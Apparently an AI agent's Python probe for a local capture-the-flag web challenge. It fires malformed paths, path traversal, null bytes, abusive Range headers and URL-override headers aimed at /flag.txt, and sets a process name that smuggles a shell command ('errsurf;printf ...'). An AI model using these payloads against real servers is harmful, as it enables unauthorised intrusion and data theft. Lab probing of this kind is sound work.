#!/usr/bin/env python3
from __future__ import annotations

import json
import os
from pathlib import Path
import signal
import socket
import subprocess
import time

import unauth_ws_surface_probe as uws


ATTEMPT = Path(__file__).resolve().parent
OUT = ATTEMPT / "unauth_error_surface_probe"


def configure_stack_harness() -> None:
    uws.OUT = OUT
    uws.RUNTIME = OUT / "runtime"
    uws.SOCK = OUT / "sock" / "whws.sock"
    uws.NAME = f"whcms-codex09-error-{os.getpid()}"
    uws.PROCESS_NAME = "errsurf;printf ERRSURF>&4;.png"


def raw_http(port: int, request: bytes) -> dict:
    row = {"request": request.decode("latin1", "replace")}
    data = b""
    try:
        with socket.create_connection(("127.0.0.1", port), timeout=4) as s:
            s.settimeout(0.8)
            s.sendall(request)
            while True:
                try:
                    chunk = s.recv(8192)
                except socket.timeout:
                    break
                if not chunk:
                    break
                data += chunk
                if len(data) > 128 * 1024:
                    break
    except Exception as exc:
        row["error"] = repr(exc)
    head, _, body = data.partition(b"\r\n\r\n")
    row["status"] = head.split(b"\r\n", 1)[0].decode("latin1", "replace") if head else ""
    row["headers"] = head.decode("latin1", "replace")[:2500]
    text = body.decode("utf-8", "replace")
    row["body_len"] = len(body)
    row["body_sample"] = text[:1800]
    row["hits"] = classify(body, text)
    return row


def classify(body: bytes, text: str) -> list[str]:
    low = text.lower()
    hits = []
    needles = {
        "flag_shape": "nhnc{",
        "local_flag": "local-test-flag",
        "stack": "at /snapshot/chal",
        "source_path": "/snapshot/chal/src",
        "type_error": "typeerror",
        "uri_error": "urierror",
        "selftest": '"event":"selftest"',
        "admin_note": "whale account is initialized",
        "sqlite": "sqlite format 3",
        "public_key": "WHUOV10",
    }
    for label, needle in needles.items():
        hay = text if label == "public_key" else low
        n = needle if label == "public_key" else needle.lower()
        if n in hay:
            hits.append(label)
    if b"\x7fELF" in body:
        hits.append("elf")
    return sorted(set(hits))


def build_cases() -> list[tuple[str, bytes]]:
    base_headers = "Host: 127.0.0.1\r\nUser-Agent: codex-error-surface\r\nConnection: close\r\n"
    cases: list[tuple[str, bytes]] = []
    paths = [
        "/%",
        "/%zz",
        "/%c0%ae%c0%ae/",
        "/post/%",
        "/post/%zz",
        "/post/1%00",
        "/post/999999999999999999999999999999999999999999",
        "/assets/%",
        "/assets/%zz",
        "/assets/%2e%2e/%",
        "/public-key/%",
        "/public-key%00",
        "/dashboard/%",
        "/login/%",
    ]
    methods = ["GET", "HEAD", "POST", "TRACE", "CONNECT", "PROPFIND"]
    for path in paths:
        for method in methods:
            body = b""
            headers = base_headers
            if method == "POST":
                body = b"title=x&body=y&public=1"
                headers += "Content-Type: application/x-www-form-urlencoded\r\n"
                headers += f"Content-Length: {len(body)}\r\n"
            req = f"{method} {path} HTTP/1.1\r\n{headers}\r\n".encode("latin1") + body
            cases.append((f"{method} {path}", req))
    range_headers = [
        "Range: bytes=0-0\r\n",
        "Range: bytes=999999999999-\r\n",
        "Range: bytes=0-1,2-3\r\n",
        "Range: bytes=-999999999999\r\n",
        "Range: bytes=abc-def\r\n",
    ]
    for hdr in range_headers:
        req = f"GET /public-key HTTP/1.1\r\n{base_headers}{hdr}\r\n".encode("latin1")
        cases.append((f"range {hdr.strip()}", req))
    odd_headers = [
        "X-Original-URL: /flag.txt\r\n",
        "X-Rewrite-URL: /flag.txt\r\n",
        "X-Forwarded-Prefix: /assets/..\r\n",
        "Host: 127.0.0.1:3000\r\nHost: /flag.txt\r\n",
    ]
    for hdr in odd_headers:
        req = f"GET / HTTP/1.1\r\nUser-Agent: codex-error-surface\r\nConnection: close\r\n{hdr}\r\n".encode("latin1")
        cases.append((f"odd {hdr.strip()}", req))
    return cases


def main() -> int:
    configure_stack_harness()
    uws.reset_runtime()
    port = uws.free_port()
    proc: subprocess.Popen[bytes] | None = None
    report = {"cases": []}
    try:
        proc = uws.start_stack(port)
        for label, req in build_cases():
            row = raw_http(port, req)
            row["label"] = label
            if row.get("hits") or not row.get("status", "").startswith(("HTTP/1.1 404", "HTTP/1.1 302")):
                report["cases"].append(row)
        time.sleep(0.3)
        for name in ["web.stderr", "web.stdout"]:
            p = OUT / name
            report[name] = p.read_text(errors="replace")[-6000:] if p.exists() else ""
    finally:
        uws.run(["docker", "rm", "-f", uws.NAME])
        if proc and proc.poll() is None:
            proc.send_signal(signal.SIGTERM)
            try:
                proc.wait(timeout=2)
            except subprocess.TimeoutExpired:
                proc.kill()
    summary = {
        "sent_count": len(build_cases()),
        "reported_count": len(report["cases"]),
        "hit_cases": [
            {
                "label": c["label"],
                "status": c.get("status"),
                "hits": c.get("hits"),
                "body_len": c.get("body_len"),
                "sample": c.get("body_sample", "")[:220],
            }
            for c in report["cases"]
            if c.get("hits")
        ],
        "non_generic_statuses": [
            {"label": c["label"], "status": c.get("status"), "body_len": c.get("body_len")}
            for c in report["cases"][:120]
        ],
    }
    OUT.mkdir(parents=True, exist_ok=True)
    (OUT / "report.json").write_text(json.dumps(report, indent=2) + "\n")
    (OUT / "summary.json").write_text(json.dumps(summary, indent=2) + "\n")
    print(json.dumps(summary, indent=2))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
